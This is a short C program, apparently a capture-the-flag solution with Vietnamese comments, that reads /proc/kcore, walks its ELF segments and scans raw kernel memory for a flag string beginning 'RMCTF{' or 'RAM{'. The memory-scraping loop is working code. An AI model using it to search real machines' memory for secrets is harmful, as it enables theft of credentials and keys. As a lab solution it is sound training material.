#define _GNU_SOURCE
#define _LARGEFILE64_SOURCE
#define _FILE_OFFSET_BITS 64
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>

int main() {
    int fd = open("/proc/kcore", O_RDONLY);
    if(fd < 0) return 1;

    uint8_t ehdr[64];
    if(read(fd, ehdr, 64) != 64) return 1;

    uint64_t phoff = *(uint64_t*)(ehdr + 32);
    uint16_t phnum = *(uint16_t*)(ehdr + 56);
    
    uint8_t *phdrs = malloc(56 * phnum);
    lseek(fd, phoff, SEEK_SET);
    if(read(fd, phdrs, 56 * phnum) <= 0) return 1;
    
    char buf[4096];
    for(int i = 0; i < phnum; i++) {
        uint32_t ptype = *(uint32_t*)(phdrs + i*56);
        uint64_t offset = *(uint64_t*)(phdrs + i*56 + 8);
        uint64_t filesz = *(uint64_t*)(phdrs + i*56 + 32);
        
        // Chi quet cac vung RAM thuc (PT_LOAD)
        if(ptype == 1 && filesz > 0) {
            printf("[+] Dang quet segment %d (size: %lu bytes)...\n", i, filesz);
            
            // Bo qua cac vung nho ao he thong (vmalloc hole) qua 1TB de tranh treo may
            if(filesz > 0x10000000000) {
                continue;
            }
            
            if (lseek(fd, offset, SEEK_SET) == (off_t)-1) {
                continue;
            }
            
            uint64_t remaining = filesz;
            while(remaining > 0) {
                uint64_t to_read = remaining > 4096 ? 4096 : remaining;
                ssize_t rb = read(fd, buf, to_read);
                if(rb <= 0) break;
                
                if(rb >= 7) {
                    for(ssize_t j=0; j<=rb-7; j++) {
                        int match = 0;
                        if(buf[j]=='R' && buf[j+1]=='M' && buf[j+2]=='C' && buf[j+3]=='T' && buf[j+4]=='F' && buf[j+5]=='{') match = 1;
                        else if(buf[j]=='R' && buf[j+1]=='A' && buf[j+2]=='M' && buf[j+3]=='{') match = 1;

                        if(match) {
                            printf("\nFLAG: ");
                            while(buf[j]!='}' && buf[j]!='\0' && j<rb) putchar(buf[j++]);
                            if(j<rb && buf[j]=='}') putchar('}');
                            exit(0);
                        }
                    }
                }
                remaining -= rb;
            }
        }
    }
    return 0;
}